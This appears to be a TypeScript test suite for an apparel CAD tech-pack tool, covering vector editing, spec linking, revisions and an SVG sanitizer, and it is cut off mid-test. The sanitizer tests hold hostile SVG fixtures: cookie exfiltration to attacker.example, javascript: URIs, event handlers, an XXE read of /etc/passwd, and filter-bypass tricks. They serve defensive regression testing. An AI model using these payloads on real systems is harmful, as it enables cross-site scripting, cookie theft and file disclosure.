import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { synchronizeCrossModuleLinks } from '../domain/manufacturingEngine';
import { createUserTraceableNumber, migrateProjectSchema, type ProductCategoryId } from '../domain/schemas';
import { validateTechPackProject } from '../domain/validationEngine';
import { sanitizeSvgContent } from '../server/assetStorageService';
import { EphemeralFilesystemR2Driver } from '../server/cloudStorageAbstraction';
import { DevelopmentBackupRecoveryService, devBackupRecoveryService } from '../server/devBackupService';
import { AccountSessionService } from '../server/securityService';
import { SqliteTechPackStore } from '../server/sqliteRepository';
import { SubmissionWorkflowService } from '../server/submissionWorkflowService';
import { DEV_FIXTURE_IDENTITIES } from '../services/authService';
import { backupRestoreService } from '../services/backupService';
import {
  changeAnnotationSpecificationLink,
  compileDrawingToSvg,
  drawingDocumentService,
  ensureHydratedDrawingDoc,
  inspectProjectDrawingLinks,
  readVectorCraftWasmDrawing,
  syncDrawingDocToVectorCraftWasm,
  type VectorCraftWasmGlobal,
  vectorCadOperations,
} from '../services/drawingAdapter';
import {
  addDrawingView,
  deleteDrawingView,
  MAX_DRAWING_TITLE_LENGTH,
  renameDrawingView,
} from '../ui/editor/drawings/drawingChanges';
import { must } from './testHelpers';

const alphaActor = DEV_FIXTURE_IDENTITIES.customer_alpha;
const staffActor = DEV_FIXTURE_IDENTITIES.run_staff;

test('Milestone 4.1: Functional 2D Vector CAD Operations, Bézier Paths, Transforms, Layers & Deletion', () => {
  const baseDoc = drawingDocumentService.createBlankDrawing(
    'front',
    'RUN-M4-CAD — Front Technical Flat',
    'training_apparel',
  );

  assert.equal(baseDoc.layers.length, 4);
  assert.ok(baseDoc.vectorObjects.length >= 3, 'Category template creates editable vector objects');
  assert.ok(baseDoc.svgPayload.includes('<svg'), 'Compiled SVG payload generated');

  // 1. Add Rectangle and Cubic Bézier Path
  let doc = vectorCadOperations.addVectorShape(baseDoc, {
    kind: 'rect',
    name: 'Chest Bonded Pocket',
    layerId: 'lyr_trims',
    x: 420,
    y: 180,
    width: 80,
    height: 110,
    radius: 4,
    seamStyle: 'single_needle_topstitch',
    fillColor: '#FFFFFF',
  });
  const rectId = doc.vectorObjects[doc.vectorObjects.length - 1].id;

  doc = vectorCadOperations.addVectorShape(doc, {
    kind: 'bezier_path',
    name: 'Ergonomic Side Panel Seam',
    layerId: 'lyr_seams',
    x: 360,
    y: 200,
    width: 60,
    height: 240,
    closed: false,
    seamStyle: 'flatlock_seam',
    points: [
      { id: 'pt_a', x: 380, y: 200, pointType: 'corner' },
      {
        id: 'pt_b',
        x: 410,
        y: 320,
        handleInX: 395,
        handleInY: 260,
        handleOutX: 425,
        handleOutY: 380,
        pointType: 'smooth',
      },
      { id: 'pt_c', x: 375, y: 440, pointType: 'corner' },
    ],
  });
  const bezierId = doc.vectorObjects[doc.vectorObjects.length - 1].id;
  assert.ok(doc.svgPayload.includes('395 260'), 'Cubic Bézier path compiled to SVG');

  // 2. Transform Objects (translate)
  doc = vectorCadOperations.transformObjects(doc, [rectId, bezierId], { dx: 12, dy: 5 });
  const movedRect = must(
    doc.vectorObjects.find((o) => o.id === rectId),
    'moved rect',
  );
  const movedBezier = must(
    doc.vectorObjects.find((o) => o.id === bezierId),
    'moved bezier',
  );
  assert.equal(movedRect.x, 432);
  assert.equal(movedRect.y, 185);
  assert.equal(movedBezier.points[1].x, 422);
  assert.equal(movedBezier.points[1].y, 325);

  // 3. Delete Objects
  doc = vectorCadOperations.deleteObjects(doc, [rectId]);
  assert.ok(!doc.vectorObjects.some((o) => o.id === rectId));
});

test('Milestone 4.2: Bidirectional POM/BOM/Construction Linking, Visual vs Spec Dimension Separation & Broken-Link Resolution', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'run-m4-link-'));
  const store = new SqliteTechPackStore(path.join(tmpDir, 'm4_link.sqlite'));

  let project = await store.createProject(alphaActor, {
    styleCode: 'RUN-M4-202',
    styleName: 'Pro Velocity Half-Tight',
    categoryId: 'shorts_trousers_leggings',
  });
  fs.rmSync(tmpDir, { recursive: true, force: true });

  // Populate an authoritative user-verified base measurement on POM 0
  const verifiedPom0 = {
    ...project.pointsOfMeasure[0],
    baseSizeValue: createUserTraceableNumber(38.5, alphaActor.userId),
  };
  project = {
    ...project,
    pointsOfMeasure: [verifiedPom0, ...project.pointsOfMeasure.slice(1)],
  };

  const frontDrw = ensureHydratedDrawingDoc(project.drawings[0], project.style.categoryId);
  const pom0 = project.pointsOfMeasure[0];
  const bom0 = project.bomEntries[0];
  const con0 = project.constructionSpecs[0];

  const originalPomBaseValue = pom0.baseSizeValue.value;
  assert.equal(originalPomBaseValue, 38.5);

  // 1. Add linked POM, BOM, and Construction annotations
  let updatedDrw = drawingDocumentService.addOrUpdateAnnotation(frontDrw, {
    id: 'ann_pom_waist',
    viewType: 'front',
    label: 'Waistband Top Width',
    annotationKind: 'callout_pom',
    leaderStyle: 'double_dimension_arrow',
    anchorX: 360,
    anchorY: 100,
    targetX: 640,
    targetY: 100,
    linkedPomId: pom0.id,
    notes: '',
  });
  updatedDrw = drawingDocumentService.addOrUpdateAnnotation(updatedDrw, {
    id: 'ann_bom_shell',
    viewType: 'front',
    label: 'Main Compression Interlock Shell',
    annotationKind: 'callout_bom',
    leaderStyle: 'elbow_arrow',
    anchorX: 480,
    anchorY: 260,
    targetX: 560,
    targetY: 210,
    linkedBomId: bom0.id,
    notes: '',
  });
  updatedDrw = drawingDocumentService.addOrUpdateAnnotation(updatedDrw, {
    id: 'ann_con_flatlock',
    viewType: 'front',
    label: 'Inseam ISO 607 Flatlock',
    annotationKind: 'callout_construction',
    leaderStyle: 'elbow_arrow',
    anchorX: 500,
    anchorY: 310,
    targetX: 580,
    targetY: 340,
    linkedConstructionId: con0.id,
    notes: '',
  });

  project = {
    ...project,
    drawings: [updatedDrw, ...project.drawings.slice(1)],
  };

  // Sync bidirectional POM backlinks
  project = synchronizeCrossModuleLinks(project);

  assert.ok(
    project.pointsOfMeasure[0].linkedDrawingAnnotationIds.includes('ann_pom_waist'),
    'POM backlink synchronized bidirectionally',
  );

  // 2. Verify Visual Canvas Distance vs Authoritative Manufacturing POM Value
  const waistAnn = must(
    project.drawings[0].annotations.find((a) => a.id === 'ann_pom_waist'),
    'waist annotation',
  );
  assert.equal(waistAnn.visualCanvasDistancePx, 280); // 640 - 360 = 280 px on canvas
  assert.equal(
    project.pointsOfMeasure[0].baseSizeValue.value,
    originalPomBaseValue,
    'Graphical annotation distance NEVER overwrites authoritative POM specification value',
  );

  // Scale all vector objects on canvas and confirm POM base value remains untouched
  const scaledDrw = vectorCadOperations.transformObjects(
    project.drawings[0],
    project.drawings[0].vectorObjects.map((o) => o.id),
    { scaleFactorX: 1.5, scaleFactorY: 1.5 },
  );
  project = {
    ...project,
    drawings: [scaledDrw, ...project.drawings.slice(1)],
  };
  assert.equal(
    project.pointsOfMeasure[0].baseSizeValue.value,
    originalPomBaseValue,
    'Scaling vector geometry NEVER mutates POM measurements',
  );

  // 3. Simulate deleting the linked POM, BOM item, and Construction spec -> verify Broken-Link Detection
  const brokenProject = {
    ...project,
    pointsOfMeasure: project.pointsOfMeasure.slice(1), // delete pom0
    bomEntries: [], // delete bom0
    constructionSpecs: [], // delete con0
  };

  const issues = inspectProjectDrawingLinks(brokenProject);
  assert.ok(issues.some((i) => i.kind === 'orphaned_pom_link' && i.annotationId === 'ann_pom_waist'));
  assert.ok(issues.some((i) => i.kind === 'orphaned_bom_link' && i.annotationId === 'ann_bom_shell'));
  assert.ok(issues.some((i) => i.kind === 'orphaned_construction_link' && i.annotationId === 'ann_con_flatlock'));

  const valReport = validateTechPackProject(brokenProject);
  assert.equal(valReport.overallStatus, 'incomplete_critical');
  assert.ok(
    valReport.findings.some((f) => f.section === 'drawings' && f.severity === 'error'),
    'Validation engine flags orphaned drawing links as critical errors',
  );

  // 4. Resolve broken links explicitly without silent reassignment (relinking POM, converting BOM/Construction to unlinked notes, and deleting orphaned callout)
  const remainingPom = brokenProject.pointsOfMeasure[0];
  let resolvedFrontDrw = drawingDocumentService.removeAnnotation(brokenProject.drawings[0], 'ann_front_1');
  resolvedFrontDrw = ensureHydratedDrawingDoc(
    {
      ...resolvedFrontDrw,
      annotations: resolvedFrontDrw.annotations.map((ann) => {
        if (ann.id === 'ann_pom_waist') {
          return changeAnnotationSpecificationLink(ann, 'pom', remainingPom.id);
        }
        if (ann.id === 'ann_bom_shell') {
          return changeAnnotationSpecificationLink(ann, 'bom');
        }
        if (ann.id === 'ann_con_flatlock') {
          return changeAnnotationSpecificationLink(ann, 'construction');
        }
        return ann;
      }),
    },
    brokenProject.style.categoryId,
  );
  const resolvedProject = synchronizeCrossModuleLinks({
    ...brokenProject,
    drawings: [resolvedFrontDrw, ...brokenProject.drawings.slice(1)],
  });

  const remainingIssues = inspectProjectDrawingLinks(resolvedProject);
  assert.equal(
    remainingIssues.filter((i) => i.severity === 'error').length,
    0,
    'All broken link errors resolved cleanly',
  );
  assert.ok(
    resolvedProject.pointsOfMeasure[0].linkedDrawingAnnotationIds.includes('ann_pom_waist'),
    'Relinked POM received backlink',
  );
});

test('Milestone 4.3: Deep SVG Security Sanitizer & Malicious Payload Rejection (Prompt 04 §13)', () => {
  // 1. Strip <script>, inline event handlers, <foreignObject>, javascript: URI, and external http:// leaks
  const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
    <script>fetch("https://attacker.example/steal?c=" + document.cookie)</script>
    <foreignObject width="100" height="100"><iframe src="javascript:alert(2)"></iframe></foreignObject>
    <a href="javascript:evil()"><text x="10" y="20" onclick="steal()">Click</text></a>
    <image href="https://evil-tracker.example/pixel.png" width="10" height="10"/>
    <style>@import url("https://evil.example/leak.css"); .cls { fill: url(https://evil.example/p); }</style>
    <path d="M 10 10 L 90 90 Z" stroke="#1C1917"/>
  </svg>`;

  const audit = sanitizeSvgContent(maliciousSvg);
  assert.equal(audit.modified, true);
  assert.ok(!audit.sanitizedSvg.includes('<script'));
  assert.ok(!audit.sanitizedSvg.includes('<foreignObject'));
  assert.ok(!audit.sanitizedSvg.includes('<iframe'));
  assert.ok(!audit.sanitizedSvg.includes('onload='));
  assert.ok(!audit.sanitizedSvg.includes('onclick='));
  assert.ok(!audit.sanitizedSvg.includes('javascript:'));
  assert.ok(!audit.sanitizedSvg.includes('https://evil-tracker.example'));
  assert.ok(!audit.sanitizedSvg.includes('@import'));
  assert.ok(audit.sanitizedSvg.includes('<path d="M 10 10 L 90 90 Z"'));
  assert.ok(audit.strippedThreats.includes('script_element'));
  assert.ok(audit.strippedThreats.includes('forbidden_embedded_element'));
  assert.ok(audit.strippedThreats.includes('inline_event_handler'));
  assert.ok(audit.strippedThreats.includes('unsafe_uri_scheme'));
  assert.ok(audit.strippedThreats.includes('external_resource_reference'));

  // 2. Reject XXE / XML ENTITY declarations outright
  const xxeSvg = `<?xml version="1.0"?><!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><svg>&xxe;</svg>`;
  assert.throws(() => sanitizeSvgContent(xxeSvg), /XML DOCTYPE\/ENTITY declarations/);

  // 3. Reject excessive node counts
  const manyNodesSvg = `<svg>${'<rect width="1" height="1"/>'.repeat(120)}</svg>`;
  assert.throws(() => sanitizeSvgContent(manyNodesSvg, { maxNodes: 50 }), /element node count/);

  // 4. Reject malformed path syntax
  const badPathSvg = `<svg><path d="M 10 10 L 20 20 <script>evil()</script>"/></svg>`;
  assert.throws(() => sanitizeSvgContent(badPathSvg), /malformed <path d=/);
});

test('Milestone 4.3b: Parser-Based SVG Allowlist Regression Suite (Bypass Prevention & Apparel Flat Preservation)', () => {
  // 1. Nested <scr<script/>ipt> reconstruction is rejected as malformed XML
  const nestedScriptSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
    <scr<script/>ipt>CANARY_NESTED_TAG</scr<script/>ipt>
  </svg>`;
  assert.throws(
    () => sanitizeSvgContent(nestedScriptSvg),
    /malformed XML/i,
    'Nested <scr<script/>ipt> tag reconstruction must be rejected',
  );

  // 2. Slash-delimited <g/onload=...> attribute bypass is rejected as malformed XML
  const slashHandlerSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
    <g/onload="CANARY_SLASH_HANDLER"/>
  </svg>`;
  assert.throws(
    () => sanitizeSvgContent(slashHandlerSvg),
    /malformed XML/i,
    'Slash-delimited /onload= attribute bypass must be rejected',
  );

  // 3. XML entity-encoded javascript: URIs (hex & decimal) are decoded before URI checking and stripped
  const entityUriSvg = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 100 100">
    <a href="&#x6a;avascript:CANARY_ENTITY_URI"><text x="5" y="15">link</text></a>
    <a xlink:href="&#106;avascript:CANARY_DEC_URI"><text x="5" y="35">link2</text></a>
  </svg>`;
  const entityAudit = sanitizeSvgContent(entityUriSvg);
  assert.equal(entityAudit.modified, true);
  assert.ok(!entityAudit.sanitizedSvg.includes('CANARY_ENTITY_URI'));
  assert.ok(!entityAudit.sanitizedSvg.includes('CANARY_DEC_URI'));
  assert.ok(!entityAudit.sanitizedSvg.toLowerCase().includes('javascript:'));
  assert.ok(entityAudit.sanitizedSvg.includes('<text x="5" y="15">link</text>'));
  assert.ok(entityAudit.strippedThreats.includes('unsafe_uri_scheme'));

  // 4. <animate> values javascript: URI, <set>, and <handler> elements are dropped
  const animateSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
    <animate attributeName="href" values="a;javascript:CANARY_ANIMATE_URI"/>
    <set attributeName="onmouseover" to="alert(1)"/>
    <handler type="text/ecmascript">alert(1)</handler>
    <rect x="10" y="10" width="80" height="80" fill="none" stroke="#1C1917"/>
  </svg>`;
  const animateAudit = sanitizeSvgContent(animateSvg);
  assert.equal(animateAudit.modified, true);
  assert.ok(!animateAudit.sanitizedSvg.includes('<animate'));
  assert.ok(!animateAudit.sanitizedSvg.includes('<set'));
  assert.ok(!animateAudit.sanitizedSvg.includes('<handler'));
  assert.ok(!animateAudit.sanitizedSvg.includes('CANARY_ANIMATE_URI'));
  assert.ok(animateAudit.sanitizedSvg.includes('<rect x="10" y="10" width="80" height="80"'));
  assert.ok(animateAudit.strippedThreats.includes('forbidden_embedded_element'));
  assert.ok(animateAudit.strippedThreats.includes('unsafe_uri_scheme'));

  // 5. data:image/svg+xml URIs are stripped/dropped across <a>, <use>, <image>, and CSS url(...)
  const dataUriSvg = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 100 100">
    <a href="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+"><text x="5" y="15">bad</text></a>
    <use href="data:image/svg+xml,%3Csvg%20id%3D%27x%27/%3E#x"/>
    <use xlink:href="https://evil.example/sprites.svg#icon"/>
    <image href="data:image/svg+xml;utf8,&lt;svg/&gt;" width="20" height="20"/>
    <rect x="5" y="5" width="30" height="30" style="fill: url(data:image/svg+xml;base64,AAAA); stroke: #1C1917;"/>
  </svg>`;
  const dataUriAudit = sanitizeSvgContent(dataUriSvg);
  assert.equal(dataUriAudit.modified, true);
  assert.ok(!dataUriAudit.sanitizedSvg.includes('data:image/svg+xml'));
  assert.ok(!dataUriAudit.sanitizedSvg.includes('<use'));
  assert.ok(!dataUriAudit.sanitizedSvg.includes('<image'));
  assert.ok(!dataUriAudit.sanitizedSvg.includes('https://evil.example'));
  assert.ok(dataUriAudit.strippedThreats.includes('unsafe_uri_scheme'));
  assert.ok(dataUriAudit.strippedThreats.includes('external_resource_reference'));

  // 6. Malformed or truncated XML is rejected cleanly (never falls back to regex)
  assert.throws(
    () => sanitizeSvgContent('<svg xmlns="http://www.w3.org/2000/svg"><g><rect width="10" height="10"/></svg>'),
    /malformed XML/i,
  );
  assert.throws(
    () => sanitizeSvgContent('<svg xmlns="http://www.w3.org/2000/svg"><path d="M 0 0 L 10 10"'),
    /malformed XML/i,
  );
  assert.throws(
    () => sanitizeSvgContent('<svg xmlns="http://www.w3.org/2000/svg"><a href="#ok" href="javascript:evil()"/></svg>'),
    /malformed XML/i,
  );
  assert.throws(
    () => sanitizeSvgContent('<svg xmlns="http://www.w3.org/2000/svg"><text>&unknownEntity;</text></svg>'),
    /entity/i,
  );

  // 7. Valid apparel flat-sketch SVG preserves geometry, fills, strokes, layers, text callouts, and internal #fragment refs
  const validFlatSketch = `<?xml version="1.0" encoding="UTF-8"?>
  <!-- Exported from VectorCraft -->
  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1000 620" width="1000" height="620" role="img" aria-label="Shell Jacket Front Flat">
    <title>Alpine Shell Jacket Front Flat</title>
    <desc>Technical apparel flat sketch</desc>
    <defs>
      <linearGradient id="grad1" x1="0%" y1="0%" x2="0%" y2="100%">
        <stop offset="0%" stop-color="#F5F5F4" stop-opacity="1"/>
        <stop offset="100%" stop-color="#E7E5E4" stop-opacity="1"/>
      </linearGradient>
      <clipPath id="clip1">
        <rect x="200" y="60" width="600" height="500"/>
      </clipPath>
      <g id="pocket1">
        <rect x="520" y="260" width="90" height="110" rx="4" fill="none" stroke="#1C1917" stroke-width="1.5"/>
      </g>
    </defs>
    <style>.stitch { stroke-dasharray: 4 2; fill: url(#grad1); }</style>
    <g id="layer_silhouette" clip-path="url(#clip1)">
      <path d="M 320 90 C 380 70 620 70 680 90 L 740 520 L 260 520 Z" fill="url(#grad1)" stroke="#1C1917" stroke-width="2.5"/>
      <line x1="500" y1="75" x2="500" y2="520" class="stitch" stroke="#44403C" stroke-width="1.5"/>
      <use href="#pocket1" x="0" y="0"/>
    </g>
    <g id="layer_callouts">
      <a href="#layer_silhouette">
        <text x="500" y="55" text-anchor="middle" font-size="14" font-family="sans-serif"><tspan>CF ZIPPER PLACKET</tspan></text>
      </a>
    </g>
  </svg>`;

  const validAudit = sanitizeSvgContent(validFlatSketch);
  assert.equal(validAudit.strippedThreats.length, 0, 'Valid flat sketch must have zero stripped threats');
  assert.ok(validAudit.sanitizedSvg.includes('fill="url(#grad1)"'), 'Internal gradient url(#grad1) preserved');
  assert.ok(validAudit.sanitizedSvg.includes('clip-path="url(#clip1)"'), 'Internal clipPath url(#clip1) preserved');
  assert.ok(validAudit.sanitizedSvg.includes('href="#pocket1"'), 'Internal <use href="#pocket1"> preserved');
  assert.ok(
    validAudit.sanitizedSvg.includes('href="#layer_silhouette"'),
    'Internal <a href="#layer_silhouette"> preserved',
  );
  assert.ok(validAudit.sanitizedSvg.includes('<path d="M 320 90 C 380 70 620 70 680 90 L 740 520 L 260 520 Z"'));
  assert.ok(validAudit.sanitizedSvg.includes('CF ZIPPER PLACKET'));

  // Idempotency: re-sanitizing the output produces identical SVG with modified=false
  const secondPass = sanitizeSvgContent(validAudit.sanitizedSvg);
  assert.equal(secondPass.sanitizedSvg, validAudit.sanitizedSvg);
  assert.equal(secondPass.modified, false);
  assert.equal(secondPass.strippedThreats.length, 0);
});

test('Milestone 4.4: Persistence, Revision Restore, Portable Archive Round-Trip, Frozen Submission Snapshots & Non-Destructive Dev Backup', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'run-m4-store-'));
  const dbPath = path.join(tmpDir, 'm4.sqlite');
  const store = new SqliteTechPackStore(dbPath);
  store.seedDevelopmentStarterIfEmpty();

  // 1. Create project and add complex vector drawing edits
  const created = await store.createProject(alphaActor, {
    styleCode: 'RUN-M4-305',
    styleName: 'Alpine Storm 3L Shell Jacket',
    categoryId: 'jackets_outerwear',
  });

  let frontDrw = ensureHydratedDrawingDoc(created.drawings[0], 'jackets_outerwear');
  frontDrw = vectorCadOperations.addVectorShape(frontDrw, {
    kind: 'rect',
    name: 'Quarter-Zip Placket',
    layerId: 'lyr_trims',
    x: 492,
    y: 70,
    width: 16,
    height: 150,
    seamStyle: 'zipper_teeth',
  });
  frontDrw = vectorCadOperations.addVectorShape(frontDrw, {
    kind: 'rect',
    name: 'Zip Welt Pocket',
    layerId: 'lyr_trims',
    x: 550,
    y: 185,
    width: 72,
    height: 16,
    seamStyle: 'single_needle_topstitch',
  });
  frontDrw = drawingDocumentService.addOrUpdateAnnotation(frontDrw, {
    id: 'ann_m4_chest',
    viewType: 'front',
    label: 'Chest Width 2.5cm Below Armhole',
    annotationKind: 'callout_pom',
    leaderStyle: 'elbow_arrow',
    anchorX: 350,
    anchorY: 220,
    targetX: 650,
    targetY: 220,
    linkedPomId: created.pointsOfMeasure[0].id,
    notes: '',
  });

  const rev2Project = await store.updateProject(alphaActor, {
    project: {
      ...created,
      drawings: [frontDrw, ...created.drawings.slice(1)],
    },
    saveRevisionSnapshot: true,
    revisionNotes: 'Rev 2.0 with Quarter-Zip Placket, Welt Pocket, and Linked Chest Callout',
  });
  assert.equal(rev2Project.revisionNumber, 2);
  const rev2ObjectCount = rev2Project.drawings[0].vectorObjects.length;
  const rev2AnnotationCount = rev2Project.drawings[0].annotations.length;
  assert.equal(rev2AnnotationCount, 3);

  // 2. Submit immutable snapshot at Revision 2
  const workflowService = new SubmissionWorkflowService(
    store,
    new EphemeralFilesystemR2Driver(path.join(tmpDir, 'r2')),
    new AccountSessionService(store.driver),
  );
  const { submission } = await workflowService.createSubmission(alphaActor, rev2Project.id, {
    customerNotes: 'Submitting Rev 2.0 2D CAD technical flat for factory review.',
    confirmedByUser: true,
    includeSubmissionPdf: false,
  });

  // 3. Mutate the working draft in Revision 3 (delete all vector objects in working draft)
  const mutatedDrw = {
    ...rev2Project.drawings[0],
    vectorObjects: [],
    annotations: [],
  };
  const rev3Project = await store.updateProject(alphaActor, {
    project: {
      ...rev2Project,
      drawings: [mutatedDrw, ...rev2Project.drawings.slice(1)],
    },
    saveRevisionSnapshot: true,
    revisionNotes: 'Rev 3.0 working draft cleared',
  });
  assert.equal(rev3Project.drawings[0].annotations.length, 0);

  // 4. Verify Staff inspecting the submitted snapshot sees the FROZEN Revision 2 drawing state!
  const fetchedSubmission = await store.getSubmissionById(staffActor, submission.id);
  const frozenSnapshotProject = migrateProjectSchema(JSON.parse(fetchedSubmission.immutablePayloadJson));
  assert.equal(frozenSnapshotProject.revisionNumber, 2);
  assert.equal(
    frozenSnapshotProject.drawings[0].vectorObjects.length,
    rev2ObjectCount,
    'Submitted snapshot freezes vector objects at submission time',
  );
  assert.equal(
    frozenSnapshotProject.drawings[0].annotations.length,
    rev2AnnotationCount,
    'Submitted snapshot freezes linked annotations at submission time',
  );

  // 5. Restore Revision 2 and verify drawing restoration
  const revisions = await store.listRevisions(alphaActor, rev3Project.id);
  const rev2Record = must(
    revisions.find((r) => r.revisionNumber === 2),
    'revision 2 record',
  );
  const restoredProject = await store.restoreRevision(alphaActor, rev3Project.id, rev2Record.id);
  assert.equal(restoredProject.drawings[0].vectorObjects.length, rev2ObjectCount);
  assert.equal(restoredProject.drawings[0].annotations.length, rev2AnnotationCount);

  // 6. Portable Archive Export & Re-Import Round-Trip
  const archive = backupRestoreService.createPortableArchive(alphaActor, restoredProject, revisions);
  const verifiedArchive = backupRestoreService.parseAndVerifyArchive(JSON.stringify(archive));
  assert.equal(
    verifiedArchive.project.drawings[0].vectorObjects.length,
    rev2ObjectCount,
    'Portable archive preserves full vector scene graph losslessly',
  );

  // 7. Non-Destructive Development Backup & Isolated Restore Verification
  const backupSvc = new DevelopmentBackupRecoveryService(
    dbPath,
    path.join(tmpDir, 'r2'),
    path.join(tmpDir, 'checkpoints'),
  );
  const backupOut = backupSvc.createConsistentDevelopmentBackup('unit-test-m4');
  assert.equal(backupOut.manifest.integrityCheck, 'ok');
  assert.equal(backupOut.manifest.securityRedactionPolicy.passwordHashesIncluded, false);
  assert.equal(backupOut.manifest.securityRedactionPolicy.rawSessionTokensIncluded, false);

  const restoreVerify = backupSvc.verifyIsolatedRestore(backupOut.sqliteSnapshotPath);
  assert.equal(restoreVerify.sqliteIntegrityCheck, 'ok');
  assert.equal(restoreVerify.starterProjectPreserved, true);
  assert.equal(restoreVerify.starterProjectOwnerUnchanged, true);

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('Milestone 4.5: VectorCraft v0.23.0 WASM Bridge Protocol & 6-Fixture Performance Benchmark Suite (Prompt 04 §15)', async () => {
  const fixtures: Array<{
    name: string;
    categoryId: ProductCategoryId;
    extraShapeCount: number;
    stressObjectCount?: number;
  }> = [
    {
      name: '1. Simple T-Shirt Flat (Front + Back)',
      categoryId: 'tshirts_polos',
      extraShapeCount: 2,
    },
    {
      name: '2. Technical Training Garment with Seams & Callouts',
      categoryId: 'training_apparel',
      extraShapeCount: 3,
    },
    {
      name: '3. Multi-Panel Outerwear Jacket with Hardware & Pockets',
      categoryId: 'jackets_outerwear',
      extraShapeCount: 4,
    },
    {
      name: '4. Trousers / Leggings with Waistband, Rise & Grading Callouts',
      categoryId: 'shorts_trousers_leggings',
      extraShapeCount: 2,
    },
    {
      name: '5. Cap / Headwear & Pack Accessory Technical Flat',
      categoryId: 'bags_packs',
      extraShapeCount: 2,
    },
    {
      name: '6. Stress Fixture (250+ Vector Objects, 50+ Callouts, 20+ Linked POMs)',
      categoryId: 'hoodies_sweatshirts',
      extraShapeCount: 10,
      stressObjectCount: 255,
    },
  ];

  for (const fx of fixtures) {
    const t0 = performance.now();
    let doc = drawingDocumentService.createBlankDrawing('front', `${fx.name} — Front Flat`, fx.categoryId);

    for (let s = 0; s < fx.extraShapeCount; s++) {
      doc = vectorCadOperations.addVectorShape(doc, {
        kind: s % 2 === 0 ? 'rect' : 'line',
        name: `Fixture Detail #${s + 1}`,
        layerId: s % 2 === 0 ? 'lyr_trims' : 'lyr_seams',
        x: 340 + s * 22,
        y: 120 + s * 18,
        width: 48,
        height: 24,
        x2: 388 + s * 22,
        y2: 144 + s * 18,
        seamStyle: 'single_needle_topstitch',
      });
    }

    if (fx.stressObjectCount) {
      const extraObjects = [...doc.vectorObjects];
      for (let i = 0; i < fx.stressObjectCount; i++) {
        extraObjects.push({
          id: `obj_stress_${i}`,
          layerId: i % 2 === 0 ? 'lyr_seams' : 'lyr_trims',
          name: `Stress Stitch Segment #${i + 1}`,
          kind: i % 3 === 0 ? 'bezier_path' : i % 3 === 1 ? 'rect' : 'line',
          x: 220 + (i % 20) * 25,
          y: 90 + Math.floor(i / 20) * 30,
          width: 24,
          height: 18,
          x2: 244 + (i % 20) * 25,
          y2: 108 + Math.floor(i / 20) * 30,
          rotation: 0,
          scaleX: 1,
          scaleY: 1,
          flipX: false,
          flipY: false,
          radius: 2,
          sides: 4,
          points:
            i % 3 === 0
              ? [
                  { id: `sp_${i}_1`, x: 220, y: 100, pointType: 'corner' },
                  {
                    id: `sp_${i}_2`,
                    x: 245,
                    y: 115,
                    handleInX: 230,
                    handleInY: 120,
                    handleOutX: 240,
                    handleOutY: 95,
                    pointType: 'smooth',
                  },
                ]
              : [],
          closed: false,
          strokeColor: '#1C1917',
          strokeWidth: 1.5,
          seamStyle: 'single_needle_topstitch',
          fillColor: 'none',
          opacity: 1,
          visible: true,
          locked: false,
          childIds: [],
        });
      }

      const stressAnnotations = [];
      for (let c = 0; c < 52; c++) {
        stressAnnotations.push({
          id: `ann_stress_${c}`,
          viewType: 'front' as const,
          label: `POM-${String(c + 1).padStart(2, '0')} Spec Point`,
          annotationKind: 'callout_pom' as const,
          badgeNumber: c + 1,
          leaderStyle: 'elbow_arrow' as const,
          anchorX: 300 + (c % 10) * 35,
          anchorY: 120 + Math.floor(c / 10) * 65,
          targetX: 340 + (c % 10) * 35,
          targetY: 95 + Math.floor(c / 10) * 65,
          visualCanvasDistancePx: 47.17,
          linkedPomId: `pom_${(c % 22) + 1}`,
          notes: '',
        });
      }

      doc = ensureHydratedDrawingDoc(
        {
          ...doc,
          vectorObjects: extraObjects,
          annotations: stressAnnotations,
        },
        fx.categoryId,
      );
      assert.ok(doc.vectorObjects.length >= 255);
      assert.equal(doc.annotations.length, 52);
    }

    const svgExportStart = performance.now();
    const exportedSvg = compileDrawingToSvg(doc, { includeCalloutOverlays: true });
    const svgExportMs = performance.now() - svgExportStart;
    const totalMs = performance.now() - t0;

    assert.ok(exportedSvg.startsWith('<svg'));
    assert.ok(svgExportMs < 150, `SVG export for ${fx.name} completed in ${svgExportMs.toFixed(2)}ms (<150ms budget)`);
    assert.ok(
      totalMs < 500,
      `Full CAD hydration + compilation for ${fx.name} completed in ${totalMs.toFixed(2)}ms (<500ms budget)`,
    );
  }

  // Verify VectorCraft v0.23.0 WASM bridge protocol synchronization
  const executedCommands: Array<{ cmd: string; params?: Record<string, unknown> }> = [];
  let openedName = '';
  let openedSvg = '';
  let opening = true;
  const mockVcWasm: VectorCraftWasmGlobal = {
    async execute(cmd, params) {
      executedCommands.push({ cmd, params });
      if (cmd === 'document.json') {
        if (opening) {
          opening = false;
          throw new Error('no document open');
        }
        return { version: 4, title: openedName, layers: [{ id: 1, name: 'Layer 1' }] };
      }
      if (cmd === 'document.serialize') return { text: openedSvg };
      return { id: executedCommands.length };
    },
    async docInspect() {
      return { layers: [], selection: [] };
    },
    async uiInspect() {
      return { tool: 'selection' };
    },
    async commands() {
      return [];
    },
    openFile(name, bytes) {
      openedName = name;
      openedSvg = new TextDecoder().decode(bytes);
      return true;
    },
    captureDownloads() {},
    files() {
      return [];
    },
    readFile() {
      return new Uint8Array();
    },
  };

  const sampleDoc = drawingDocumentService.createBlankDrawing('front', 'VC Bridge Sync Test', 'training_apparel');
  const syncResult = await syncDrawingDocToVectorCraftWasm(mockVcWasm, sampleDoc);
  assert.ok(syncResult.syncedObjectCount >= 3);
  assert.match(openedName, /run-studio-front.*\.svg$/);
